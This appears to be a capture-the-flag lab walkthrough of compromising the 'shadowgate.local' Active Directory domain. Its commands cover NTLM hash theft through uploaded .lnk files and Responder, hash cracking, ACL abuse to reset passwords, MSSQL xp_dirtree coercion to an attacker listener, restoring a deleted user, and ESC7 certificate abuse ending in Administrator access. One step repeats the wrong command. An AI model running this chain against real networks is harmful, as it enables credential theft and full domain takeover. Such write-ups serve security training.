# ShadowGate 2
### Port Enumeration
Rustscan:
```bash
rustscan -a 10.1.92.85 -g -- -Pn
10.1.92.85 -> [53,80,88,139,135,389,445,464,593,1433,3268,3269,3389,5985,9389,49666,49670,49664,49668,49678,49675,49672,49665,49694,49698,49736,54311]

```

Nmap TCP:
```bash
sudo nmap -sTCV -Pn -open -T4 10.1.92.85 -p 53,80,88,139,135,389,445,464,593,1433,3268,3269,3389,5985,9389,49666,49670,49664,49668,49678,49675,49672,49665,49694,49698,49736,54311
[sudo] password for kali: 
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-02 20:42 -0400
Nmap scan report for 10.1.92.85
Host is up (0.029s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-title: ShadowGate | Advanced Cyber Security Solutions
|_http-server-header: Microsoft-IIS/10.0
| http-methods: 
|_  Potentially risky methods: TRACE
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-08-03 00:42:32Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: shadowgate.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-08-03T00:44:00+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=SG-DC01.shadowgate.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:SG-DC01.shadowgate.local
| Not valid before: 2025-12-07T17:46:45
|_Not valid after:  2026-12-07T17:46:45
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
1433/tcp  open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
| ms-sql-info: 
|   10.1.92.85:1433: 
|     Version: 
|       name: Microsoft SQL Server 2019 RTM
|       number: 15.00.2000.00
|       Product: Microsoft SQL Server 2019
|       Service pack level: RTM
|       Post-SP patches applied: false
|_    TCP port: 1433
| ms-sql-ntlm-info: 
|   10.1.92.85:1433: 
|     Target_Name: SHADOWGATE
|     NetBIOS_Domain_Name: SHADOWGATE
|     NetBIOS_Computer_Name: SG-DC01
|     DNS_Domain_Name: shadowgate.local
|     DNS_Computer_Name: SG-DC01.shadowgate.local
|     DNS_Tree_Name: shadowgate.local
|_    Product_Version: 10.0.17763
|_ssl-date: 2026-08-03T00:44:00+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2026-08-03T00:37:49
|_Not valid after:  2056-08-03T00:37:49
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: shadowgate.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-08-03T00:44:00+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=SG-DC01.shadowgate.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:SG-DC01.shadowgate.local
| Not valid before: 2025-12-07T17:46:45
|_Not valid after:  2026-12-07T17:46:45
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: shadowgate.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-08-03T00:44:00+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=SG-DC01.shadowgate.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:SG-DC01.shadowgate.local
| Not valid before: 2025-12-07T17:46:45
|_Not valid after:  2026-12-07T17:46:45
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: SHADOWGATE
|   NetBIOS_Domain_Name: SHADOWGATE
|   NetBIOS_Computer_Name: SG-DC01
|   DNS_Domain_Name: shadowgate.local
|   DNS_Computer_Name: SG-DC01.shadowgate.local
|   DNS_Tree_Name: shadowgate.local
|   Product_Version: 10.0.17763
|_  System_Time: 2026-08-03T00:43:20+00:00
|_ssl-date: 2026-08-03T00:44:00+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=SG-DC01.shadowgate.local
| Not valid before: 2026-07-18T09:38:28
|_Not valid after:  2027-01-17T09:38:28
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49670/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49672/tcp open  msrpc         Microsoft Windows RPC
49675/tcp open  msrpc         Microsoft Windows RPC
49678/tcp open  msrpc         Microsoft Windows RPC
49694/tcp open  msrpc         Microsoft Windows RPC
49698/tcp open  msrpc         Microsoft Windows RPC
49736/tcp open  msrpc         Microsoft Windows RPC
54311/tcp open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
| ms-sql-ntlm-info: 
|   10.1.92.85:54311: 
|     Target_Name: SHADOWGATE
|     NetBIOS_Domain_Name: SHADOWGATE
|     NetBIOS_Computer_Name: SG-DC01
|     DNS_Domain_Name: shadowgate.local
|     DNS_Computer_Name: SG-DC01.shadowgate.local
|     DNS_Tree_Name: shadowgate.local
|_    Product_Version: 10.0.17763
|_ssl-date: 2026-08-03T00:44:00+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2026-08-03T00:37:49
|_Not valid after:  2056-08-03T00:37:49
| ms-sql-info: 
|   10.1.92.85:54311: 
|     Version: 
|       name: Microsoft SQL Server 2019 RTM
|       number: 15.00.2000.00
|       Product: Microsoft SQL Server 2019
|       Service pack level: RTM
|       Post-SP patches applied: false
|_    TCP port: 54311
Service Info: Host: SG-DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-08-03T00:43:21
|_  start_date: N/A

```

### SMB enumeration

generation host resolution file with Netexec to add to /etc/hosts.
![[Pasted image 20260802204419.png]]

Anonymous and Guest account share enumeration is not possible.
![[Pasted image 20260802204809.png]]

### Web Enumeration

enumeration web service path with "Feroxbuster".
```bash
feroxbuster --url http://shadowgate.local -w ~/tools/wordlist/big2_ah9bf3.txt 

```
![[Pasted image 20260802214318.png]]

During manual website checking, found teams member name.
![[Pasted image 20260805232830.png]]

So I created a username list using  "Username-anarchy" it could be useful after.
```bash
~/tools/username-anarchy/username-anarchy -i names.txt  > users.txt
```

Enumerating VHOST using FFuF. Found "dev" as a subdomain.
![[Pasted image 20260802214232.png]]

Since the DC has DNS (port 53), I used "Nslookup" to see the endpoint resolution. It is on the same IP so will add it to /etc/hosts on the same line as the DC.
![[Pasted image 20260802215017.png]]
![[Pasted image 20260802214939.png]]

Enumerating paths for new hostname with "Feroxbuster". It seams that we have a login and upload pages.
```bash
feroxbuster --url http://dev.shadowgate.local -w ~/tools/wordlist/big2_ah9bf3.txt -C 404   
```
![[Pasted image 20260802215409.png]]
![[Pasted image 20260802215420.png]]

I Accessed the upload page and 1st thing I noticed that we're connected as the user "mitch.r". there was no session in the header and did tried anything beside enumerating paths. It seams that the service was build with a logged in user.
![[Pasted image 20260802215858.png]]


I did try to upload malicious code with diffrent extension and no control or block was observed.
![[Pasted image 20260802223458.png]]

### NTLM theft

Since we can upload file to the target, lets try to steal an NTLM using "Impacket-ntlmrelayx".

But first, we need to craft a malicious file that will connect to our server on execution.

Using ntlm_theft.py to generate malicious files:
```bash
python3 ~/tools/win_vic/ntlm_theft/ntlm_theft.py -s 10.200.76.178 -f clickme -g all
```

We lunch our listener and then uploading the .lnk file. with few seconds, we see an attempt from "SHADOWGATE/MITCH.R" but wont authenticate to it since SMB singing is required.
![[Pasted image 20260802224456.png]]

Instead, using "responder" will at least give as the hash. 
And it was captured.
```bash
sudo responder -I tun0 
```
![[Pasted image 20260802224631.png]]

### hash cracking 

Using "Hachcat" to crack the NTLM hash:
```bash
hashcat -a 0 -m 5600 mitch.hash ~/tools/wordlist/rockyouAH9BF3.txt 
```
And we've got "mitch.r" password!
![[Pasted image 20260802224935.png]]

We can valid creds using "netexec".
![[Pasted image 20260802225310.png]]

### Bloodhound result
"Netexec" failed to produce bloodhound files with "mitch.r" creds but "Bloodhound-python" was a success.
```shell
bloodhound-python  -u MITCH.R -p snitch1993 -c All --zip -d shadowgate.local -dc SG-DC01.shadowgate.local -ns 10.1.92.85
```

After analyzing "Bloodhound" result, we can see "mitch.r"m has "ForceChangePassword" ACL over "ryan.j" and "milo.w".
![[Pasted image 20260804203100.png]]

And we also notice that "milo.w" have "WriteOwner" over "svc_mssql" ancount wich I think is the bread crumb to follow.
![[Pasted image 20260804203227.png]]

So first, changing "milo.w":
```bash
net rpc password "milo.w" 'Password123!' -U shadowgate.local/MITCH.R%<password> -S SG-DC01.shadowgate.local
```

We can confirm it with Netexec
![[Pasted image 20260804204951.png]]

Then tried to change "svc_mssql" password but it did fail.
![[Pasted image 20260804210118.png]]

the second technique mentioned was to use "targetkerberoasting.py" and surprisingly, it dumped "Administrator" Kerberos TGS hash.
![[Pasted image 20260804214915.png]]

Even Hashcat could it crack it with Rockyou.txt wordlist, this is a big findning.
![[Pasted image 20260804214938.png]]

at last, using "impacket-owneredit" and "impacket-dacledit" to change the ownership of the target object was necessary in order to change "svc_mssql" password.
```bash
$ impacket-owneredit -action write -new-owner 'milo.w' -target 'svc_mssql' shadowgate.local/milo.w:'Password123!'  
$ impacket-dacledit -action 'write' -rights FullControl -principal milo.w -target 'SVC_MSSQL' shadowgate.local/milo.w:'Password123!' 
$ net rpc password "svc_mssql" 'Password123!' -U "shadowgate.local"/"milo.w"%'Password123!' -S "SG-DC01.shadowgate.local"
```

![[Pasted image 20260804221601.png]]
![[Pasted image 20260804221613.png]]

And we can verify it using Netexec.
![[Pasted image 20260804221652.png]]

### Abusing "svc_mssql"

We saw that our targeted host have an MSSQL port open at port enumeration so lets try to get shell with our last compromised account.
![[Pasted image 20260804222141.png]]

even thought "netexec" didn't indicate "PAWNED", I tried "impacket-mssqlclient" and did get a session.
![[Pasted image 20260804222157.png]]

Enabling a CMD was blocked.
![[Pasted image 20260804224757.png]]

But after too many tries and enumerating as guided on hacktricks.wiki, I was able to intercept a hash by trying to accss a remote server, which was running Responder, from the MSSQL session with `xp_dirtree \<lister IP>\test`
![[Pasted image 20260804225423.png]]

And success! We've got "bogdan.r" NTLM hash and it was cracked with Hashcat.
![[Pasted image 20260804225620.png]]

![[Pasted image 20260804225642.png]]

### Compromising a privileged user

From Bloodhound, we can see we the "shortest path form onwed object" querry that our last compromised user have a GenericAll ACL over "oscar.m", who is a member of IT-Support group.
![[Pasted image 20260804230323.png]]

So first lets change his password:
```bash
net rpc password "oscar.m" 'Password123!' -U "shadowgate.local"/"bogdan.r"%<password> -S "SG-DC01.shadowgate.local"    
```

But we notice that there is some logon hour logon restriction that is blocking us.
![[Pasted image 20260804231153.png]]

Since we have "GenericAll" over this user we can then remove the logon hour attribute by using BloodyAD.
```bash
bloodyad -d shadowgate.local -u bogdan.r -p <password> -H 10.1.92.85 set object oscar.m logonHours 
```

![[Pasted image 20260805114835.png]]

And now can have a session.
![[Pasted image 20260805115322.png]]

### Reincarnation of a deleted user

Connected to target using "oscar.m" creds, since he is a remote manager users.

At first while doing some manual enumeration we could find an interesting email in our user folder that mention the user "sam.h" , who manage CA, to be deleted and It also mention a vulnerable AD template on the DC.

No such user was found. So I am assuming it was deleted.

By running "winpeas.exe", we can observe 4 vulnerable templates. 
![[Pasted image 20260805201943.png]]

After reading an article explaining the Lifecycle of a deleted Active directory Object, the user "sam.h" might be restored if it's not physically deleted (or hard deleted).

to verify that we can get the deleted object container using Get-ADObejct:
```powershell
Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects -Property * | Format-List Name, ObjectGUID, Deleted, DistinguishedName
```

![[Pasted image 20260805214615.png]]

"Sam.h" is still in the "Deleted Object" so, we can try to restore it by using "Restore-ADObject":
```powershell
Restore-ADObject -Identity <ObjectGUID>
```

And now, "sam.h" is back as a domain user.
![[Pasted image 20260805213804.png]]

After running "bloodhound" again, We can see that we have a"GenericAll" ACL over it with the user "oscar.m"
![[Pasted image 20260805213958.png]]

So, let's reset its password using "BloodyAD".
```shell
bloodyad -d shadowgate.local -u oscar.m -p 'Password123!' -H 10.1.92.85 set password sam.h 'Passw0rd123!' 
```

![[Pasted image 20260805214707.png]]

And it ours now!
![[Pasted image 20260805214759.png]]

### AD CS abuse

now lets enumerate CA  with "sam.h". since the default LDAP schema is set to LDAPS, we have to set it to LDAP since there is no port number 636 observed while enumerating ports at the beginning of the exercise. I think this was blocked as mentioned in the discovered Email.
```bash
certipy-ad find -u 'sam.h@shadowgate.local' -p 'Passw0rd123!' -dc-ip 10.1.92.85  -ldap-scheme ldap -vulnerable -enable  
```

![[Pasted image 20260805230232.png]]

We meet the requirement to abuse ESC7 on CA with "sam.h" who is in "ManageCA".

the exploit is executed in this order:
	1- adding "sam.h" as "officer"
```bash
certipy-ad find -u 'sam.h@shadowgate.local' -p 'Passw0rd123!' -dc-ip 10.1.92.85  -ldap-scheme ldap -vulnerable -enable  
```
![[Pasted image 20260805230747.png]]

	2- adding a new tempate in CA
```bash
certipy-ad ca -u 'sam.h@shadowgate.local' -p 'Passw0rd123!' -dc-ip 10.1.92.85  -dc-host SG-DC01.shadowgate.local -ldap-scheme ldap -ca Shadowgate-CA -enable-template 'SubCA' 
```
![[Pasted image 20260805230924.png]]

	3- requesting certificate as "Administrator" using the new template
```bash
certipy-ad req -u 'sam.h@shadowgate.local' -p 'Passw0rd123!' -dc-ip 10.1.92.85  -dc-host SG-DC01.shadowgate.local -ldap-scheme ldap -ca Shadowgate-CA -template 'SubCA' -upn 'ADMINISTRATOR@SHADOWGATE.LOCAL'
```
![[Pasted image 20260805231314.png]]

	4-request issue via its ID  
```bash
certipy-ad ca -u 'sam.h@shadowgate.local' -p 'Passw0rd123!' -dc-ip 10.1.92.85  -dc-host SG-DC01.shadowgate.local -ldap-scheme ldap -ca Shadowgate-CA -issue-request 6
```
![[Pasted image 20260805231451.png]]

	5- retreive a certificate with that same issue 
```bash
certipy-ad req -u 'sam.h@shadowgate.local' -p 'Passw0rd123!' -dc-ip 10.1.92.85  -dc-host SG-DC01.shadowgate.local -ldap-scheme ldap -ca Shadowgate-CA -retrieve 6
```
![[Pasted image 20260805231643.png]]

	6- Finally, we authenticated using written certificate to get the administrator NT hash and a TGT.
```
bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.1.92.85 -ldap-scheme ldap
```
![[Pasted image 20260805231946.png]]

Now we can simply using administrator NT hash  to have a shell with "evil-winrm".
![[Pasted image 20260805232135.png]]


Happy Hunting!


---
*Tools and references:*
https://github.com/urbanadventurer/username-anarchy/releases/tag/v0.6
https://github.com/Greenwolf/ntlm_theft
https://github.com/CravateRouge/bloodyAD
https://www.systoolsgroup.com/how-to/restore-deleted-active-directory-user-account/
https://seriotonctf.github.io/BloodyAD-Cheatsheet/index.html
https://ring0shady.github.io/posts/adcs-complete-attack-guide/#esc7--vulnerable-ca-acls-manageca--managecertificates
https://www.kali.org/tools/bloodyad/